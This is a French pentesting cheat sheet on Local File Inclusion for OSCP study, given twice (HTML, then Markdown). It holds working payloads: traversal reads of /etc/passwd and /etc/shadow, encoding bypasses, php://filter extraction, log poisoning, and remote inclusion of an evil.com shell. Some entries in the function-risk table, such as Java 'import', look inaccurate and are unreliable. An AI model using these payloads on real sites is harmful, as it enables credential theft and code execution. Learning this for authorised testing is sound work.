<h1>🗂️ LFI (Local File Inclusion) – Cheatlist & Guide Complet</h1>
<p>La vulnérabilité LFI (Local File Inclusion) permet d’inclure des fichiers locaux sur le serveur via une entrée utilisateur non filtrée. Elle est courante en PHP, mais peut exister sur d’autres stacks (Node.js, Java, .NET…).<br />
Cette page détaille les fonctions à risque, méthodes de détection, exploitation avancée, extraction de fichiers sensibles, et astuces pour l’OSCP.</p>
<hr />
<h2>📌 Fonctions d’Inclusion à Risque</h2>

Langage | Fonction | Lit le fichier | Exécute le fichier | Accepte une URL distante | Niveau de risque
-- | -- | -- | -- | -- | --
PHP | include(), include_once() | ✅ | ✅ | ✅ | 🔴 Très dangereux
  | require(), require_once() | ✅ | ✅ | ❌ | 🟠 Dangereux
  | file_get_contents() | ✅ | ❌ | ✅ | 🟡 Risqué
  | fopen(), file() | ✅ | ❌ | ❌ | 🟢 Lecture seule
NodeJS | fs.readFile() | ✅ | ❌ | ❌ | 🟢 Lecture seule
  | res.render() | ✅ | ✅ | ❌ | 🟠 Dangereux
Java | import | ✅ | ✅ | ✅ | 🔴 Très dangereux
.NET | include | ✅ | ✅ | ✅ | 🔴 Très dangereux
  | Response.WriteFile() | ✅ | ❌ | ❌ | 🟢 Lecture seule


<hr />
<h2>🕵️‍♂️ Détection d’une vulnérabilité LFI</h2>
<h3>1. Tester les paramètres suspects</h3>
<ul>
<li><p>Chercher des paramètres comme <code>page=</code>, <code>file=</code>, <code>template=</code>, <code>lang=</code>, <code>view=</code>…</p>
</li>
<li><p>Exemple d’URL :</p>
<pre><code>http://target.com/index.php?page=home
</code></pre>
</li>
</ul>
<h3>2. Payloads de base</h3>
<ul>
<li><p><code>/etc/passwd</code> (Linux)</p>
<pre><code>http://target.com/index.php?page=/etc/passwd
</code></pre>
</li>
<li><p><code>C:\Windows\win.ini</code> (Windows)</p>
<pre><code>http://target.com/index.php?page=C:\Windows\win.ini
</code></pre>
</li>
</ul>
<h3>3. Bypass de filtrage</h3>
<ul>
<li><p>Encodage URL :<br />
<code>/etc/passwd</code> → <code>%2fetc%2fpasswd</code></p>
</li>
<li><p>Double encodage :<br />
<code>%252e%252e%252fetc%252fpasswd</code></p>
</li>
<li><p>Ajout de null byte (si PHP < 5.3) :<br />
<code>/etc/passwd%00</code></p>
</li>
</ul>
<h3>4. Traversal de répertoire</h3>
<ul>
<li><p><code>../../../../etc/passwd</code></p>
</li>
<li><p>Utiliser différents niveaux jusqu’à atteindre la racine</p>
</li>
</ul>
<h3>5. Détection de allow_url_include</h3>
<ul>
<li><p>Tester l’inclusion d’une URL distante :</p>
<pre><code>http://target.com/index.php?page=http://evil.com/shell.txt
</code></pre>
<p>Si le contenu est exécuté, <code>allow_url_include</code> est activé (PHP).</p>
</li>
<li><p>Vérifier la configuration via LFI :</p>
<pre><code>http://target.com/index.php?page=/etc/php.ini
</code></pre>
</li>
</ul>
<hr />
<h2>⚡ Exploitation avancée</h2>
<h3>1. Extraction de fichiers sensibles</h3>
<ul>
<li><p><strong>Linux</strong></p>
<ul>
<li><p><code>/etc/passwd</code> : Liste des utilisateurs</p>
</li>
<li><p><code>/etc/shadow</code> : Hashs des mots de passe (si droits root)</p>
</li>
<li><p><code>/var/www/html/config.php</code> : Credentials d’applications web</p>
</li>
<li><p><code>/proc/self/environ</code> : Variables d’environnement, parfois injection de shell</p>
</li>
</ul>
</li>
<li><p><strong>Windows</strong></p>
<ul>
<li><p><code>C:\Windows\win.ini</code> : Fichier système lisible</p>
</li>
<li><p><code>C:\xampp\apache\conf\httpd.conf</code> : Config Apache</p>
</li>
<li><p><code>C:\inetpub\wwwroot\web.config</code> : Credentials appli .NET</p>
</li>
</ul>
</li>
</ul>
<h3>2. Extraction et décodage base64</h3>
<p>Si le contenu du fichier est affiché mais encodé, utiliser :</p>
<pre><code class="language-bash">echo "<contenu_base64>" | base64 -d
</code></pre>
<p>Exemple :<br />
Injection PHP pour afficher le contenu en base64 :</p>
<pre><code class="language-php"><?php echo base64_encode(file_get_contents('/etc/passwd')); ?>
</code></pre>
<p>Puis décoder côté attaquant.</p>
<h3>3. Log Poisoning (Web Shell via LFI)</h3>
<ul>
<li><p>Injecter du PHP dans les logs (ex : User-Agent)</p>
</li>
<li><p>Inclure le fichier de log via LFI :</p>
<pre><code>http://target.com/index.php?page=/var/log/apache2/access.log
</code></pre>
<p>Si le log est inclus et interprété, possibilité d’exécuter du code.</p>
</li>
</ul>
<h3>4. Inclusion de wrappers PHP</h3>
<ul>
<li><p><code>php://filter</code> pour encoder/décoder :</p>
<pre><code>http://target.com/index.php?page=php://filter/read=convert.base64-encode/resource=config.php
</code></pre>
<p>Permet d’extraire des fichiers protégés et de les décoder.</p>
</li>
<li><p><code>php://input</code> pour inclure du code envoyé en POST</p>
</li>
</ul>
<h3>5. Inclusion de fichiers distants (RFI)</h3>
<ul>
<li><p>Si <code>allow_url_include</code> activé :</p>
<pre><code>http://target.com/index.php?page=http://evil.com/shell.txt
</code></pre>
<p>(rare, mais critique)</p>
</li>
</ul>
<hr />
<h2>🛠️ Outils et automatisation</h2>
<ul>
<li><p><strong>LFISuite</strong> : Automatisation de la détection et exploitation LFI</p>
</li>
<li><p><strong>Fimap</strong> : Scanner LFI/RFI</p>
</li>
<li><p><strong>Burp Suite</strong> : Automatisation d’injection de payloads</p>
</li>
<li><p><strong>wfuzz/gobuster</strong> : Fuzzing de paramètres pour trouver des vecteurs LFI</p>
</li>
</ul>
<hr />
<h2>📝 Payloads utiles</h2>
<ul>
<li><p>Linux : <code>/etc/passwd</code>, <code>/etc/hosts</code>, <code>/proc/self/environ</code>, <code>/var/log/auth.log</code></p>
</li>
<li><p>Windows : <code>C:\Windows\win.ini</code>, <code>C:\boot.ini</code>, <code>C:\xampp\php\php.ini</code></p>
</li>
</ul>
<hr />
<h2>🚩 Conseils & Astuces OSCP</h2>
<ul>
<li><p>Toujours tester les traversals (<code>../</code>) sur tous les paramètres</p>
</li>
<li><p>Tester l’encodage double et les wrappers PHP</p>
</li>
<li><p>Rechercher les fichiers de configuration d’applications web (WordPress, Joomla, etc.)</p>
</li>
<li><p>Penser à log poisoning si upload désactivé</p>
</li>
<li><p>Automatiser avec des outils pour gagner du temps</p>
</li>
</ul>
<hr />
<h2>🔗 Ressources complémentaires</h2>
<ul>
<li><p><a href="https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion">PayloadAllTheThings – LFI</a></p>
</li>
<li><p><a href="https://owasp.org/www-community/attacks/Path_Traversal">OWASP – File Inclusion</a></p>
</li>
</ul>
<hr />
<p><em>Complète cette page avec tes propres payloads, retours d’expérience et cas particuliers rencontrés lors de tes pentests OSCP !</em></p>
# 🗂️ LFI (Local File Inclusion) – Cheatlist & Guide Complet

La vulnérabilité LFI (Local File Inclusion) permet d’inclure des fichiers locaux sur le serveur via une entrée utilisateur non filtrée. Elle est courante en PHP, mais peut exister sur d’autres stacks (Node.js, Java, .NET…).  
Cette page détaille les fonctions à risque, méthodes de détection, exploitation avancée, extraction de fichiers sensibles, et astuces pour l’OSCP.

---

## 📌 Fonctions d’Inclusion à Risque

| **Langage** | **Fonction** | **Lit le fichier** | **Exécute le fichier** | **Accepte une URL distante** | **Niveau de risque** |
|------------|-------------|--------------------|-----------------------|-----------------------------|----------------------|
| **PHP**    | `include()`, `include_once()` | ✅ | ✅ | ✅ | 🔴 Très dangereux |
|            | `require()`, `require_once()` | ✅ | ✅ | ❌ | 🟠 Dangereux      |
|            | `file_get_contents()`         | ✅ | ❌ | ✅ | 🟡 Risqué         |
|            | `fopen()`, `file()`           | ✅ | ❌ | ❌ | 🟢 Lecture seule  |
| **NodeJS** | `fs.readFile()`               | ✅ | ❌ | ❌ | 🟢 Lecture seule  |
|            | `res.render()`                | ✅ | ✅ | ❌ | 🟠 Dangereux      |
| **Java**   | `import`                      | ✅ | ✅ | ✅ | 🔴 Très dangereux |
| **.NET**   | `include`                     | ✅ | ✅ | ✅ | 🔴 Très dangereux |
|            | `Response.WriteFile()`        | ✅ | ❌ | ❌ | 🟢 Lecture seule  |

---

## 🕵️‍♂️ Détection d’une vulnérabilité LFI

### 1. **Tester les paramètres suspects**
- Chercher des paramètres comme `page=`, `file=`, `template=`, `lang=`, `view=`…
- Exemple d’URL :  
  ```
  http://target.com/index.php?page=home
  ```

### 2. **Payloads de base**
- `/etc/passwd` (Linux)  
  ```
  http://target.com/index.php?page=/etc/passwd
  ```
- `C:\Windows\win.ini` (Windows)  
  ```
  http://target.com/index.php?page=C:\Windows\win.ini
  ```

### 3. **Bypass de filtrage**
- Encodage URL :  
  `/etc/passwd` → `%2fetc%2fpasswd`
- Double encodage :  
  `%252e%252e%252fetc%252fpasswd`
- Ajout de null byte (si PHP < 5.3) :  
  `/etc/passwd%00`

### 4. **Traversal de répertoire**
- `../../../../etc/passwd`
- Utiliser différents niveaux jusqu’à atteindre la racine

### 5. **Détection de allow_url_include**
- Tester l’inclusion d’une URL distante :  
  ```
  http://target.com/index.php?page=http://evil.com/shell.txt
  ```
  Si le contenu est exécuté, `allow_url_include` est activé (PHP).

- Vérifier la configuration via LFI :  
  ```
  http://target.com/index.php?page=/etc/php.ini
  ```

---

## ⚡ Exploitation avancée

### 1. **Extraction de fichiers sensibles**

- **Linux**
  - `/etc/passwd` : Liste des utilisateurs
  - `/etc/shadow` : Hashs des mots de passe (si droits root)
  - `/var/www/html/config.php` : Credentials d’applications web
  - `/proc/self/environ` : Variables d’environnement, parfois injection de shell

- **Windows**
  - `C:\Windows\win.ini` : Fichier système lisible
  - `C:\xampp\apache\conf\httpd.conf` : Config Apache
  - `C:\inetpub\wwwroot\web.config` : Credentials appli .NET

### 2. **Extraction et décodage base64**

Si le contenu du fichier est affiché mais encodé, utiliser :
```bash
echo "<contenu_base64>" | base64 -d
```
Exemple :  
Injection PHP pour afficher le contenu en base64 :
```php
<?php echo base64_encode(file_get_contents('/etc/passwd')); ?>
```
Puis décoder côté attaquant.

### 3. **Log Poisoning (Web Shell via LFI)**

- Injecter du PHP dans les logs (ex : User-Agent)
- Inclure le fichier de log via LFI :
  ```
  http://target.com/index.php?page=/var/log/apache2/access.log
  ```
  Si le log est inclus et interprété, possibilité d’exécuter du code.

### 4. **Inclusion de wrappers PHP**

- `php://filter` pour encoder/décoder :
  ```
  http://target.com/index.php?page=php://filter/read=convert.base64-encode/resource=config.php
  ```
  Permet d’extraire des fichiers protégés et de les décoder.

- `php://input` pour inclure du code envoyé en POST

### 5. **Inclusion de fichiers distants (RFI)**

- Si `allow_url_include` activé :
  ```
  http://target.com/index.php?page=http://evil.com/shell.txt
  ```
  (rare, mais critique)

---

## 🛠️ Outils et automatisation

- **LFISuite** : Automatisation de la détection et exploitation LFI
- **Fimap** : Scanner LFI/RFI
- **Burp Suite** : Automatisation d’injection de payloads
- **wfuzz/gobuster** : Fuzzing de paramètres pour trouver des vecteurs LFI

---

## 📝 Payloads utiles

- Linux : `/etc/passwd`, `/etc/hosts`, `/proc/self/environ`, `/var/log/auth.log`
- Windows : `C:\Windows\win.ini`, `C:\boot.ini`, `C:\xampp\php\php.ini`

---

## 🚩 Conseils & Astuces OSCP

- Toujours tester les traversals (`../`) sur tous les paramètres
- Tester l’encodage double et les wrappers PHP
- Rechercher les fichiers de configuration d’applications web (WordPress, Joomla, etc.)
- Penser à log poisoning si upload désactivé
- Automatiser avec des outils pour gagner du temps

---

## 🔗 Ressources complémentaires

- [[PayloadAllTheThings – LFI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion)](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion)
- [[OWASP – File Inclusion](https://owasp.org/www-community/attacks/Path_Traversal)](https://owasp.org/www-community/attacks/Path_Traversal)

---

*Complète cette page avec tes propres payloads, retours d’expérience et cas particuliers rencontrés lors de tes pentests OSCP !*